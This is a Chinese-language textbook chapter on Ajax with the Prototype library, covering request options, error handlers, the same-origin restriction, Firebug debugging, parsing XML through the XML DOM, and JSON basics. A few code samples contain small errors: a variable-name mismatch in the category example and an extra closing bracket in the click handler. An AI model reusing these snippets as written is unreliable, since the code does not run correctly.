// convert the lines of text into DOM items in an unordered list
var ul = document.createElement("ul");
for (var i = 0; i < lines.length; i++) {
var li = document.createElement("li");
li.innerHTML = lines[i];
ul.appendChild(li);
}

// place the list onto the page in the transcriptarea div
$("#transcriptareaasync").appendChild(ul);
}
```

### 示例 12.12 使用 Ajax.Request

请注意，当 Prototype 调用事件处理程序时，它会将底层 XMLHttpRequest 对象（我们称其为 ajax）作为第一个参数传递。这样，事件处理程序仍然可以像以前一样访问该对象的 responseText 和其他属性。表 12.4 列出了 Ajax.Request 对象公开的常见事件选项：

表 12.4 Ajax.Request 公开的事件选项

| Event Option | Occurs When... |
| :--- | :--- |
| onSuccess | 请求成功完成 |
| onFailure | 请求不成功 |
| onComplete | 请求完成，无论成功或不成功 |
| onException | 请求期间发生异常 |
| on### | 请求以错误代码 ### 失败（例如 on404、on500 等） |





## 处理错误

另外两个常见的处理事件是 onFailure 和 onException 事件。如果请求出现问题，了解这一点非常重要，以便我们可以纠正问题。示例 12.13 展示了带有错误处理程序的前一个程序的修改版本，以及请求失败时会出现的窗口截图。

处理错误的函数接受一个可选的第二个参数，表示发生的任何异常。我们使用异常对象的 message 属性来显示发生错误的相关信息。如果 Ajax 代码中存在某种语法错误，也会发生 onException 事件，因此设置事件处理程序以告知是否出错非常重要；否则，调试编写不良的 Ajax 请求几乎是不可能的。本教材不详细讨论 JavaScript 异常，但如果您对该主题感兴趣，请参阅本章的参考文献部分。

```
// called when the Display Transcript Async button is clicked
function displayTranscriptClickAsync3() {
  new Ajax.Request(
    "ajax_files/transcript.txt",
    {
      method: "get",
      onSuccess: ajaxCompleted,
      onFailure: ajaxFailed,
      onException: ajaxFailed
    }
  );
}

function ajaxCompleted(ajax) {
  // ...
}

function ajaxFailed(ajax, exception) {
  var msg = "Error making Ajax request:\n\n";
  if (exception) {
    msg += "Exception: " + exception.message;
  } else {
    msg += "Server status:\n" + ajax.status + " " + ajax.statusText +
      "\n\nServer response text:\n" + ajax.responseText;
  }
  alert(msg);
}
```

### 示例 12.13 带有错误处理的 Prototype Ajax 请求

![](img/b9238616310716971170a44e5b96fc70_472_0.png)

### 带有错误处理的 Prototype Ajax 请求（输出）

在大多数页面中，您可能不会弹出错误消息，而是会使用 DOM 将其注入页面中的某个元素。我们鼓励您使用 ajaxFailed 函数作为模板，提供更用户友好的错误处理。

## Ajax.Updater

在 Ajax 编程中，一种常见的模式是从服务器获取文本或 HTML 数据，然后将该数据直接放入页面中的某个元素。为了方便此操作，Prototype 提供了一个名为 Ajax.Updater 的对象。该对象的构造函数接受三个参数：一个表示页面元素 id 的字符串，一个表示要获取的 URL 的字符串，以及花括号中的一组其他选项（后两个参数与 Ajax.Request 对象的前两个参数相同）。其一般语法如示例 12.14 所示。

```
new Ajax.Updater(
  "id",
  "url",
  {
    option: value,
    option: value,
    ...
    option: value
  }
);
```

### 示例 12.14 Ajax.Updater 的语法模板

例如，本章中我们的第一个同步 Ajax 代码示例从名为 notes.txt 的文件获取文本，并将其直接放入 id 为 output 的元素中。要使用 Ajax.Updater 做同一件事，您将编写示例 12.15 中所示的代码。

```
function loadClick() {
    new Ajax.Updater(
        "output",
        "ajax_files/notes.txt",
        {
            method: "get"
        }
    );
}
```

### 示例 12.15 使用 Ajax.Updater

Prototype 还有其他一些有用的 Ajax 功能，我们不会详细讨论。例如，表单的 DOM 对象有一个名为 request 的强大方法，可以在一次调用中使用 Ajax 自动提交表单。还有一个名为 serialize 的方法，它将表单中的所有查询参数和值打包并作为字符串返回。

Prototype 提供了一些其他有用的 Ajax 对象。其中之一是 Ajax.PeriodicalUpdater，它类似于 Ajax.Updater，但通过按给定间隔获取 URL 的数据来反复更新元素的内容。当您想要轮询服务器以获取最新数据时，这很有用。另一个是 Ajax.Responders，它允许您创建通用处理程序来处理整个页面上任何 Ajax 请求的事件。本教材不详细讨论这些对象，但 Prototype 的网站提供了文档和示例。

## 12.2.5 Ajax 安全性与调试

> 安全注意事项
> Ajax 代码只能连接到当前页面的 Web 服务器。

Ajax 的能力是有限的。Ajax 代码只能从托管页面的同一 Web 服务器获取文件。这可能会令人沮丧，因为这意味着您无法从硬盘可靠地测试 Ajax 代码。您需要将其上传到 Web 上才能使其工作。

此限制之所以存在是有充分理由的。如果 Ajax 代码可以连接到任意网站，恶意网站就很容易窃取个人信息并在您的浏览器中造成混乱。这些限制有助于保护 Web 免受攻击。

如果您尝试连接到不允许的 URL，您的代码将引发异常。如果您使用的是 Prototype，其 Ajax.Request 对象将触发 onException 事件，您可以选择处理它。Firebug 中的异常对象如图 12.4 所示。

![](img/b9238616310716971170a44e5b96fc70_473_0.png)

### 图 12.4 Firebug 中的 Ajax 异常

Ajax 还为调试带来了一些独特的问题。代码中的一个小错误可能导致页面上没有任何变化，或者页面上出现未定义的值。很难判断您是否甚至从 Web 服务器请求了任何数据，如果请求了，返回了什么数据。

Firebug 有一个 Net 选项卡，显示浏览器为您的页面发起的所有 HTTP 请求。检查此选项卡可以告诉您 Ajax HTTP 请求是否已发送。如果没有，您应该仔细检查构建请求对象的那一行是否有错误。如果请求确实已发送，您可以单击其旁边的 [+] 来检查其 URI、随其发送的任何参数以及返回的确切响应。图 12.5 显示了 Firebug Net 选项卡的外观。

![](img/b9238616310716971170a44e5b96fc70_474_0.png)

### 图 12.5 Firebug Net 选项卡

如果您的请求不起作用，请检查请求 URL，以确保它是您预期的 URL。您还可以通过将其复制/粘贴到新窗口或选项卡中的浏览器地址栏来测试此 URL，以查看是否可以在浏览器中正常获取数据。如果 URL 没问题，请查看 Response 子选项卡，看看服务器返回了什么数据。是您预期的数据吗？如果是，问题出在处理该数据的代码中，您可以回退到传统的 JavaScript 调试技术来找出问题所在。

## 自我检查

- 5. XMLHttpRequest 对象有几个重要属性。以下每个属性如何使用：onreadystatechange、readyState 和 status？
- 6. 您的 JavaScript 代码如何知道 Ajax 请求的结果何时到达？（答案是否取决于您执行的是同步请求还是异步请求？）如何访问从 Web 服务器检索到的文本数据？
- 7. Prototype 以哪些方式使 Ajax 编程更加容易？
- 8. 使用 Prototype 创建 Ajax 请求时，如何指定请求是 HTTP GET 还是 POST？
- 9. Prototype 的 Ajax.Request 和 Ajax.Updater 之间有什么区别？何时适合使用每个？
- 10. Ajax 代码受到哪些安全限制，Ajax 为何设计了这些安全限制？如何检测您的程序何时违反了此类限制？

## 12.3 XML

到目前为止，我们已通过使用 XMLHttpRequest 对象（以及 Prototype AJAX 封装器）异步连接网站与动态数据，完成了 Ajax 过程的前三个步骤。但请求的用处取决于它获取的数据。我们在之前的示例中获取的数据是纯文本，但 Web 上的许多有用数据采用其他格式。在本节中，我们将讨论一种非常广泛使用的数据格式，称为 XML，以及如何在 Ajax 代码中解析 XML 数据，从而完成 Ajax 过程。

### 12.3.1 什么是 XML？

历史上，大量数据以纯文本形式存储，使用空格、换行符和各种其他字符来分隔数据片段。例如，示例 12.16 中的数据可能表示聊天消息日志，其中时间后跟一个 |，后跟用户名，后跟另一个 |，后跟消息。

```
1:57 | Jessica Miller | So do we have a title yet?
1:58 | Marty Stepp | I was hoping we'd use one that is a pun on my name?
2:03 | Jessica Miller | sheesh
...
```

### 示例 12.16 作为格式化文本的聊天记录

要处理或重新组织文本聊天数据，首先需要按 \n 换行符拆分字符串，然后按 | 拆分每一行，等等；真是麻烦。此外，这里没有标准化；我们只是编造了上述格式，不太可能有其他软件使用相同的格式。因此，您不太可能找到任何现成的工具来帮助您拆分和处理数据。

XML 是一种更正式的存储结构化文本数据的方式，旨在标准化数据存储方式并摆脱上述这种拼凑的格式。在许多情况下，XML 数据比纯文本更易于处理。XML 是一种用于创建标记以存储层次数据的规范。XML 描述了一种基于标记的文本标记语法，但不描述应该或不应该使用哪些标记。可以通过创建一组标记、属性，并决定哪些标记应嵌套在其他标记内等，来创建基于 XML 的格式。

可以将 XML 视为 HTML，但没有关于哪些标记是合法的预定义规则。XML 语法看起来很像 HTML 语法，带有 < 和 > 中的标记，但 XML 旨在存储数据，而不仅仅是表示网页。您不是拥有一组固定的标记可用，而是可以编造有助于最佳组织数据的标记。之前的消息数据，转换为 XML 后，可能具有示例 12.17 所示的外观。

```
<?xml version="1.0" encoding="UTF-8"?>
<messages>
<message time="1:57" sender="Jessica Miller">
So do we have a title for the book yet?
</message>
<message time="1:58" sender="Marty Stepp">
I was hoping we'd use one that is a pun on my name?
</message>
<message time="2:03" sender="Jessica Miller">sheesh</message>
</messages>
```

### 示例 12.17 作为 XML 的聊天记录





我们之所以说它可能具有XML的外观，是因为编写这个软件系统的人可以随意编造任何一组标签和属性。我们选择创建一个名为message的标签，带有一个名为sender的属性。编写这个应用程序的其他人可能会想出一组不同的标签，但该语言的整体标签语法和格式将是相同的。

查看前面的XML聊天消息数据时，您的反应可能是：“我不喜欢XML版本；它是一个更大的数据文件，而且实际上比以前更难阅读。”但重要的是，XML对于计算机来说易于读取和处理。使用XML的最大好处之一是，由于它非常普遍且高度标准化，存在大量用于解析（读取和解释）XML数据的优秀工具和库。如果您将数据格式化为XML，就不必编写大量字符串分割和错误检查代码来处理它。示例12.18显示了另一个用于表示电子邮件消息数据的虚构XML文件。

```
<?xml version="1.0" encoding="UTF-8"?>
<email>
<to>Jove</to>
<from>Jani</from>
<subject>Reminder</subject>
<body>
Hey honey,
Don’t forget to pick me up this weekend!
Love, Jani
</body>
</email>
```

## 示例 12.18 电子邮件消息的XML表示

如前所述，XML与HTML非常相似。这并非巧合：XML及其前身SGML被设计为类似于HTML语法的更严格子集，而HTML5已发展为采用XML的理念和规范，这是旧HTML对XML语法要求的一种适应。

XML在Web及其他许多地方都有应用。许多Web服务器和数据库以XML格式显示其数据以供处理。名为“Web服务”的应用程序使用XML在Web上交换消息和发送命令。RSS新闻源以XML格式存储。甚至几种常见的文档格式（例如OpenOffice.org的文档）在内部也以XML存储。

## 12.3.2 XML文档结构、架构和DTD

合法的XML文档必须遵循标准结构。它以XML声明开始，该声明声明这是一个XML文档以及其编写所使用的版本和语言。在声明之后是文档标签，即封装文档中所有其他内容的单个最外层标签。在HTML中，这是html标签。在我们前面的XML示例中，它分别是messages和email标签。

一般来说，任何标签、属性和文本的组合都可以出现在XML文档的文档标签内。但是，如果XML文档的有效性非常重要，您可以定义规则来规定允许在何处使用哪些标签和属性。架构是一个可选文档，用于描述在您的XML语言中哪些标签和数据是合法的。工具可以验证XML文件，以确保它们与给定的架构匹配。HTML5具有一个架构；这使得W3C验证器可以检查HTML文件，以确保它们符合HTML5标准。

XML架构可以用多种不同的语言指定，包括文档类型定义（DTD）和W3C XML架构。尽管架构在正式环境中非常有用且很多时候是必需的，但我们不会在本教程中详细探讨它们。

**架构**
描述在给定XML语言中哪些标签和数据是合法的文档。

## 12.3.3 处理XML数据

假设我们有一个可用的Web服务器数据源，它可以接受查询并以XML返回结果。在Web上，数据源通常以这种方式访问。在本节中，让我们考虑一个名为books.php的数据源，它允许搜索在线书店待售图书的目录。您可以通过两种方式查询books.php。如果您在不带查询参数的情况下请求页面，例如在浏览器中请求以下URL：

```
http://webster.cs.washington.edu/books.php
```

您将收到一个包含所有待售图书类别的XML响应，如示例12.19所示。

```
<categories>
  <category>children</category>
  <category>computers</category>
  <category>cooking</category>
  <category>finance</category>
</categories>
```

## 示例 12.19 无查询参数的图书XML输出

您还可以使用类别参数请求页面：

```
http://webster.cs.washington.edu/books.php?category=cooking
```

在这种情况下，您将看到该类别中所有图书的详细信息，如示例12.20所示。

```
<books>
  <book category="cooking" year="2009" price="22.00">
    <title>Breakfast for Dinner</title>
    <author>Amanda Camp</author>
  </book>
  <book category="cooking" year="2010" price="75.00">
    <title>21 Burgers for the 21st Century</title>
    <author>Stuart Reges</author>
  </book>
  <book category="cooking" year="2005" price="30.00">
    <title>The Four Food Groups of Chocolate</title>
    <author>Victoria Kirst</author>
  </book>
</books>
```

## 示例 12.20 带类别参数的图书XML输出

我们希望编写一个网页，允许用户使用Ajax搜索书店的库存。该页面将动态读取和处理这些XML数据并在页面上显示。我们将从示例12.21所示的HTML代码开始。该页面包含一个id为categories的列表，我们希望在页面加载时将所有图书类别注入其中。当这些类别出现且用户单击其中一个时，该类别中待售的图书应出现在id为books的列表内。

```
<div>
<p>Categories:</p>
<ul id="categories">
<li>Fetching...</li>
</ul>
</div>
<div>
<p>Books for sale:</p>
<ul id="books">
<li>Choose a category...</li>
</ul>
</div>
```

## 示例 12.21 获取图书XML数据的相关HTML

假设包含示例12.21代码的HTML页面链接到一个JavaScript文件。我们其余的讨论将集中在该JavaScript文件的内容以及如何使用Ajax获取和显示XML类别/图书数据上。

## responseXML属性

在JavaScript中，使用Ajax获取XML数据，与获取文本数据类似。XMLHttpRequest对象包含一个responseXML属性，它是处理JavaScript中XML数据的关键。responseXML属性与responseText类似，但它不将数据表示为长字符串，而是将其表示为链接对象树。具体来说，responseXML属性的值是一个XML文档对象模型（DOM）对象，它是此树的根。XML DOM树表示XML数据中每个标签和属性的方式，类似于HTML DOM树表示网页中所有元素的方式（如DOM章节中所示）。

获取和处理XML数据的修订模板如示例12.22所示。步骤与在Ajax中处理文本数据时相同，只是我们引用ajax.responseXML。

```
new Ajax.Request("URL",
{
method: "get",
onSuccess: name
});
function name(ajax) {
do something with ajax.responseXML;
}
```

## 示例 12.22 使用Ajax处理XML数据的语法模板

## JavaScript的XML DOM

XMLHttpRequest对象的responseXML属性表示从服务器发回的整个XML文档。该文档对文档中所有XML元素和内容具有子引用。例如，如果我们从示例12.19获取书店类别列表，则responseXML文档的第一个子节点表示<categories>标签。这个第一个子节点又对其内部的内容（例如每个<category>标签）具有子引用。

与HTML DOM一样，您通常不会通过直接遍历子引用来导航XML DOM树。相反，您在节点上调用方法，以请求与特定标签或类名匹配的子节点列表。访问此类子节点的最常用方法名为getElementsByTagName。示例12.23演示了此方法的用法，表12.5列出了XML DOM节点的相关方法。

```
var name = ajax.responseXML.getElementsByTagName("tag");
for (var i = 0; i < name.length; i++) {
    do something with the node at name[i];
}
```

## 示例 12.23 处理XML文档子节点的语法模板

| 方法名 | 描述 |
|---|---|
| getElementsByTagName | 返回当前元素中与给定标签名匹配的元素数组 |
| getAttribute | 返回节点中给定名称的属性值（如果未找到该属性，则为null） |

## 表 12.5 XML DOM元素节点方法

一旦您从responseXML请求了要处理的相关节点集，就可以通过检查其属性与这些节点进行交互。许多相关属性在表12.6中列出。

| 属性名 | 描述 |
|---|---|
| tagName, nodeName | 节点的标签，例如"book"或"categories" |
| nodeValue | 节点内部直接包含的文本内容 |
| nodeType | 表示节点类型的整数：1表示元素，2表示属性，3表示文本，...，9表示文档节点。 |
| attributes | 表示此元素属性的节点数组 |
| childNodes | 包含在此节点内的子节点数组 |
| firstChild, lastChild | 对此节点子节点列表中第一个/最后一个元素的引用 |
| nextSibling, previousSibling | 对具有相同父节点的前一个/下一个节点的引用 |
| parentNode | 对树中此节点上方节点的引用 |

## 表 12.6 XML DOM元素节点属性





要想正确遍历 XML DOM 树，理解树中包含的节点及其连接方式非常重要。它与 HTML DOM 非常相似，只不过 Prototype 不扩展 XML DOM，因此使用起来稍微困难一些。具体来说，XML DOM 中有两个需要注意的陷阱：

1. DOM 树不仅包含 XML 数据中的元素节点，还包含这些元素之间的任何空白或文本节点。遍历 DOM 树时通常需要避开这些文本节点，但在获取元素内部的文本时必须检查它们。

2. 你不能像在 HTML DOM 中那样直接通过名称访问元素的属性。必须在元素的节点上使用 getAttribute 方法来访问其属性。

让我们逐一检查这两个方面。请参考示例 12.19 中的 XML 数据：

```
<categories>
<category>children</category>
<category>computers</category>
...
</categories>
```

如预期，ajax.responseXML 的 firstChild 指向表示 categories 标签的 DOM 节点。但 categories 标签的 firstChild 并不是表示 children 类别的节点：相反，它是一个表示 XML 第二行中 <category> 标签前空白的纯文本节点。没错；XML DOM 的设计者认为我们可能想要检查节点之间的空白。更糟糕的是：如果你试图读取每个 category 节点的文本以在页面上显示每个类别的名称，你不能直接从 category DOM 节点访问它。你必须请求 category 节点的 firstChild，它是一个包含 category 标签内文本的文本节点，然后向该文本节点请求其 nodeValue 属性，这最终会将文本作为字符串返回给你。

作者对这一设计决策感到困惑，更困惑的是无法切换它。尽管如此，DOM 的工作方式就是这样，因此当这些文本节点出现时，我们必须忽略它们。图 12.6 显示了前面部分 XML 的 DOM 树图。

![](img/b9238616310716971170a44e5b96fc70_480_0.png)

### 图 12.6 教材类别数据的 XML DOM 树

避开烦人的空白文本节点的最佳方法是，始终通过在某个父节点（或整个 responseXML 文档）上调用 getElementsByTagName 来获取节点组，并尽可能避免使用 firstChild 和 nextSibling 等相对链接。

有了这些新知识，我们可以编写代码来处理书店类别。首先，让我们使用 window.onload 处理程序启动对 books.php 的 Ajax 请求，如示例 12.24 所示。当 Ajax 数据到达时，将调用尚未编写的 showCategories 函数。

```
window.onload = function() {
    new Ajax.Request("books.php",
    {
        method: "GET",
        onSuccess: showCategories,
        onFailure: ajaxFailed,    // function shown in previous sections
        onException: ajaxFailed
    });
};
```

### 示例 12.24 使用 Ajax 获取书店类别的 JavaScript 代码

示例 12.25 中的 showCategories 代码向 responseXML 请求所有表示 <category> 标签的节点。getElementsByTagName 方法返回一个数组，因此我们将从 0 到数组长度遍历其每个元素。（从技术上讲，它不是数组，而是一个 NodeList 对象，其行为很像数组，允许你通过索引访问节点并具有 length 属性）。

我们想要为每个类别在页面上添加一个 li 标签。我们通过检查 XML category 节点的 firstChild 来获取类别的名称，它是一个包含类别文本的文本节点。该文本节点的 nodeValue 就是我们要找的文本。我们创建一个新的 li DOM 元素，将类别名称放入其 innerHTML，然后将其放置到页面上。

```
function showCategories(ajax) {
    // add all categories from the XML to the page's bulleted list
    var categories = ajax.responseXML.getElementsByTagName("category");
    for (var i = 0; i < categories.length; i++) {
        var categoryNode = categories[i].firstChild.nodeValue;

        // create a new <li> tag and add it to the page
        var li = document.createElement("li");
        li.innerHTML = categoryName;
        $("categories").appendChild(li);
    }
}
```

- 类别：
  - 儿童
  - 计算机
  - 烹饪
  - 金融

待售图书：

- 选择一个类别...

### 示例 12.25 处理书店类别 XML 的 JavaScript 代码

现在让我们检查第二个 XML DOM 陷阱，它与检查属性有关。当我们使用 HTML DOM 时，可以通过名称访问节点的属性。例如，如果变量 textbox 指向 input 标签的 DOM 元素，我们可以编写类似 textbox.value 或 textbox.disabled 的表达式，分别检查该 input 标签的 value 或 disabled 属性。

使用 XML DOM 时，你不能以这种方式直接访问属性。相反，你必须在 DOM 节点对象上调用 getAttribute 方法，它接受属性名称作为参数并返回属性值。如果节点没有这样的属性，则返回 null。这个改变并不太难做到，但可能很难记住，忘记它可能会导致棘手的错误。

为了说明这个问题，让我们继续我们的图书示例。当用户单击类别名称时，我们希望该类别的所有图书列表出现在页面的图书列表中。为此，我们需要为每个类别的 li 项附加一个 onclick 处理程序，如示例 12.26 所示。

```
var li = document.createElement("li"); // add a new <li> to the page
li.innerHTML = categoryName;
li.onclick = categoryClick;
$("categories").appendChild(li);
```

### 示例 12.26 将 onclick 处理程序附加到类别列表项

categoryClick 处理程序函数应该向 books.php 发起第二个 Ajax 请求，这次带有一个名为 category 的查询参数，其值为类别名称。通过带有此参数请求 books.php，它不会将所有类别列表作为结果发送回给我们，而是会发送该类别中所有图书的 XML 列表。示例 12.27 显示了此函数的代码。

```
function categoryClick() {
    new Ajax.Request("books.php?category=" + this.innerHTML,
    {
        method: "GET",
        onSuccess: showBooks,
        onFailure: ajaxFailed,
        onException: ajaxFailed
    });
}
```

### 示例 12.27 类别的单击处理程序

一旦我们发起需要查询参数的 Ajax 请求，传递给 Ajax.Request 对象的 URL 参数就会变得混乱。手动拼接包含大量 ? 和 & 符号的长字符串来指定多个查询参数非常麻烦。此外，如果这是一个 POST 请求，这种方法也行不通。为了解决这个问题，Prototype 提供了一个 parameters 选项，你可以将其传递给 Ajax.Request，以 name: value 格式指定参数，如示例 12.28 所示。

```
new Ajax.Request("URL",
{
    parameters: {name: value, name: value, ..., name: value},
    onSuccess: functionName,
    ...
});
```

### 示例 12.28 带有 parameters 选项的 Ajax.Request 语法模板

示例 12.29 中的代码利用这种改进的样式，使请求 URL 和参数保持分离且更清晰。

```
function categoryClick() {
new Ajax.Request("books.php",
{
method: "GET",
parameters: {category: this.innerHTML},
onSuccess: showBooks,
onFailure: ajaxFailed,
onException: ajaxFailed
});
});
```

### 示例 12.29 带有参数的改进单击处理程序

当 XML 数据到达时，将调用 showBooks 函数。现在让我们编写该函数。回顾一下，当指定 category 参数时，books.php 的 XML 输出具有以下格式，如示例 12.20 所示。

```
<books>
<book category="cooking" year="2009" price="22.00">
<title>Breakfast for Dinner</title>
<author>Amanda Camp</author>
</book>
<book category="cooking" year="2010" price="75.00">
<title>21 Burgers for the 21st Century</title>
<author>Stuart Reges</author>
</book>
</books>
```

假设我们想要在页面上以项目符号形式显示 XML 中的每本书，格式如下：

- Breakfast for Dinner, by Amanda Camp (2009)

为此，我们需要以比之前检查 category 节点更复杂的方式检查每个 book 节点。我们将从类似以下的代码开始。

```
function showBooks(ajax) {
var books = ajax.responseXML.getElementsByTagName("book");
for (var i = 0; i < books.length; i++) {
do something with books[i];
}
}
```

我们需要每本书的标题、作者和年份。标题和作者是 book 节点的子节点，但它们是哪个子节点呢？是 firstChild.nextSibling.nextSibling 吗？不值得那样去追踪节点。相反，你可以再次调用 getElementsByTagName，但这次是在 book 节点对象本身上调用，将 title 和 author 作为标签名传递给它。尽管每个 book 节点内部这些标签各只有一个，但 getElementsByTagName 返回一个数组，因此我们必须从该数组中访问元素 [0]：

```
var authorNode = books[i].getElementsByTagName("author")[0];
```

然后我们可以访问 authorNode.firstChild.nodeValue 来获取作者姓名。
图书出版的年份不是 book 节点内部的子元素；它是一个名为 year 的属性。（为什么？因为为这个应用程序设计 XML 的人决定它应该是


那样)。要获取 year 属性的值，我们可以在 book 节点对象上调用 getAttribute，将 "year" 作为参数传递。

示例 12.30 展示了 showBooks 函数的完整代码。代码遍历每个 book 节点对象，从每个节点中检索各种子元素文本和属性。然后它创建一个新的 li HTML DOM 对象来显示这些信息，并将其插入到页面中。代码示例还显示了用户单击 "cooking" 类别后的页面输出。

```
function showBooks(ajax) { // add books from XML to the page's bullet list
    var books = ajax.responseXML.getElementsByTagName("book");
    for (var i = 0; i < books.length; i++) {
        var titleNode = books[i].getElementsByTagName("title")[0];
        var authorNode = books[i].getElementsByTagName("author")[0];
        var title = titleNode.firstChild.nodeValue;
        var author = authorNode.firstChild.nodeValue;
        var year = books[i].getAttribute("year");
        var li = document.createElement("li");
        li.innerHTML = title + ", by " + author + " (" + year + ")";
        $("books").appendChild(li);
    }
}
```

- 儿童
- 计算机
- 烹饪
- 金融

- 晚餐吃早餐，作者 Amanda Camp (2009)
- 21世纪的21种汉堡，作者 Smart Reges (2010)
- 巧克力的四大食物类别，作者 Victoria Krist (2005)

## 示例 12.30 处理图书 XML 的 JavaScript 代码

用户可能希望能够查看几个不同的类别。当页面上单击某个类别时，应该清除上一个类别的任何图书。为此，showBooks 的开头需要一个循环，从图书列表中移除第一个子节点，直到不再有子节点为止。

```
while ($("books").firstChild) { // clear out the list of categories
    $("books").removeChild($("books").firstChild);
}
```

## 自我检查

- 11. 什么是 XML？使用 XML 表示数据的主要动机是什么？
- 12. XML 看起来很像 HTML。两者之间是什么关系？XML 和 HTML 的语法有何相似之处和不同之处？XML 中哪些标签是合法的？
- 13. 在处理 XML 数据时，架构和 DTD 有什么用处？
- 14. 如何在 JavaScript 中获取 XML？哪些对象表示来自服务器的 XML 数据？
- 15. 每个 XML DOM 节点对象包含哪两个方法，以及三个有用的属性？
- 16. 哪条语句可以从使用 Ajax 从服务器发回的 XML 数据集中检索所有 vehicle 标签？哪条语句可以访问第一个 vehicle 的 model 属性？

## 12.4 JSON

虽然 XML 是一种多功能且有用的数据交换格式，但它并非没有缺陷。其语法冗长，可能难以阅读，解析 XML 数据可能是一项苦差事，因为 XML DOM 不总是能轻松访问你想要处理的数据。

### JavaScript 对象表示法 (JSON)

一种通过将数据编码为类似于一组 JavaScript 对象声明的文本来交换数据的技术。

为了规避 XML 的这些缺陷，JavaScript 开发者 Douglas Crockford 提出了一种新颖的数据交换方式，他将其命名为 JavaScript 对象表示法，简称 JSON。JSON 与 JavaScript 的语法和用法紧密相关，但许多其他语言和环境也可以使用它。所有现代 Web 浏览器现在都原生支持 JSON，并且有库可以为旧浏览器添加 JSON 支持。有关原生 JSON 浏览器支持的更多信息，请参见本章的参考资料部分。Web 上的许多数据仍然以 XML 形式存储和访问，但 JSON 在近年来稳步流行起来。

与 XML 类似，JSON 是一种纯文本数据格式。JSON 数据也易于人类阅读，并且在某种程度上是自描述的。JSON 允许层次结构数据，即值中嵌套值。JSON 数据可以由 JavaScript（以及其他语言）解析，并可以使用 AJAX 在一台机器与另一台机器之间传输。除了语法细节之外，JSON 与 XML 之间的显著区别在于：JSON 数据通常比等效的 XML 数据更简短、更不杂乱；JSON 数据通常更简单地创建、读取和写入；并且 JSON 数据可以使用内置的 JavaScript 命令完全解析，而不需要像 XML 那样使用单独的文档对象模型 (DOM)。

### 12.4.1 JavaScript 对象字面量

要理解和欣赏 JSON，我们必须首先讨论 JavaScript 语法中之前章节未介绍的一个方面：声明对象的语法。JavaScript 允许你通过在花括号之间编写一组属性名/值对来声明单个对象。这与 Java 或 C# 等其他面向对象语言有些不同，在这些语言中，你必须先创建一个新的对象类，然后再创建该类的对象。JavaScript 没有类；你只需逐个声明对象，然后即可使用它们。示例 12.31 演示了该语法。

```
{
fieldName: value,
fieldName: value,
...
fieldName: value
}
```

### 示例 12.31 语法模板：JavaScript 对象字面量

当你声明对象字面量时，通常将其存储在变量中，然后在代码的其他地方使用该变量。你可以使用熟悉的点表示法访问对象的属性，例如 object.propertyName。使用类似数组的语法访问属性也是合法的，即在方括号内的引号中放置属性名，例如 object["propertyName"]。示例 12.32 演示了使用 JavaScript 对象。属性可以是任何类型的数据，例如简单的数字或字符串，或者像示例中 friends 属性那样的数组。请注意，你可以通过将函数声明为属性来在对象中包含方法。该方法可以通过 this 属性引用被调用对象的字段和方法来访问它们，如示例中的 getBeloved 所示。

```
var person = {
 name: "Philip J. Fry",
 age: 23,
 weight: 172.5,
 friends: ["Farnsworth", "Hermes", "Zoidberg"],
 getBeloved: function() { return this.name + " loves Leela"; }
};
```

```
alert(person.age); // 23
alert(person["weight"]); // 172.5
alert(person.friends[2]); // Zoidberg
alert(person.getBeloved()); // Philip J. Fry loves Leela
```

### 示例 12.32 声明和使用 JavaScript 对象

对象字面量可以作为参数传递给期望它们的函数。本章前面我们展示了使用 Prototype 的 Ajax.Request 的语法，这涉及在一组 {} 花括号内传递各种请求选项。这种语法实际上是在传递一个包含各种选项作为其属性的对象。Prototype 的作者在 Ajax.Request 内部编写的代码会检查此对象，并使用其属性值来影响其请求对象的行为。

这只是对 JavaScript 中对象的基本理解；本教材未包含关于面向对象 JavaScript 特性的完整讨论。例如，可以创建“原型”对象，提供类似于 Java 和其他语言中类和继承等功能的优势。有关面向对象 JavaScript 编程的更详细讨论的链接，请参见参考资料部分。

### 12.4.2 JSON 数据格式

与 XML 类似，JSON 是一种用于数据交换的格式规范。但 XML 将数据表示为一组嵌套标签（有点像 HTML 的一种方言），而 JSON 使用与 JavaScript 对象字面量语法基本相同的语法来表示数据。

理解语法的最佳方法是将 JSON 数据对象与等效的 XML 数据进行比较。假设我们想要编写一个带有 JavaScript Ajax 代码的页面，并想要访问服务器上 Web 服务返回的聊天历史记录 XML 数据。XML 数据可能具有示例 12.33 所示的格式。

```
<?xml version="1.0" encoding="UTF-8"?>
<messages>
 <message time="1:57" sender="Jessica Miller">
 So do we have a title for the book yet?
 </message>
 <message time="1:58" sender="Marty Stepp">
 I was hoping we'd use one that is a pun on my name?
 </message>
 <message time="2:03" sender="Jessica Miller">sheesh</message>
</messages>
```

### 示例 12.33 XML 中的聊天日志数据

示例 12.34 显示了一个基本等效的 JSON 数据片段。服务器发回的文本与你键入的用于声明存储相关数据的对象的 JavaScript 源代码相同。在此示例中，该对象具有一个名为 messages 的单个属性，该属性是一个存储三个元素的数组。这三个数组元素中的每一个都是带有三个 proper 的嵌套对象。



名为 time、sender 和 body 的属性，它们全都是字符串。此数据的语法本质上与声明 JavaScript 对象的语法相同。JSON 之所以得名，是因为它使用 JavaScript 的对象字面量表示法来存储数据。

```
{
 "messages": [
 {
 "time": "1:57",
 "sender": "Jessica Miller",
 "body": "So do we have a title for the book yet?"
 },
 {
 "time": "1:58",
 "sender": "Marty Stepp",
 "body": "i was hoping we'd use one that is a pun on my name?"
 },
 {
 "time": "2:03",
 "sender": "Jessica Miller",
 "body": "sheesh"
 }
 ]
}
```

## 示例 12.34 聊天日志 JSON 数据

JSON 的数据格式与 JavaScript 对象的表示法并不完全相同。例如，JSON 中所有对象属性名都必须用引号括起来。另外，JSON 对象不能将函数作为属性，且出于兼容性原因，某些字符在 JSON 数据中是被禁止的。但大部分情况下，你可以认为这两种语法是相同的。（例如，JSON 数据中的空白字符通常无关紧要，字符串内部除外。）

使 JSON 成为存储 Ajax 数据的巧妙格式的关键在于，JavaScript 可以轻松获取此类文本并将其作为 JavaScript 代码执行，从而创建并返回 JSON 数据所表示的对象。然后你可以直接访问对象中的所有属性和数据，而无需遍历任何 DOM。太棒了！在下一节中，我们将演示一个完整示例。

## 12.4.3 处理 JSON 数据

获取 JSON 数据与获取 XML 数据并无不同；你可以使用本章前面介绍过的相同 Ajax 对象。回顾一下，Prototype 可以帮助我们使用 Ajax.Request 检索数据，如示例 12.35 所示。这部分与获取 XML 数据的方式完全相同。

```
function handleJsonData() {
 new Ajax.Request("chatlog.php?date=20120219",
 {
 method: "GET",
 onSuccess: ajaxSuccess,
 onFailure: ajaxFailed,
 onException: ajaxFailed
 });
}
```

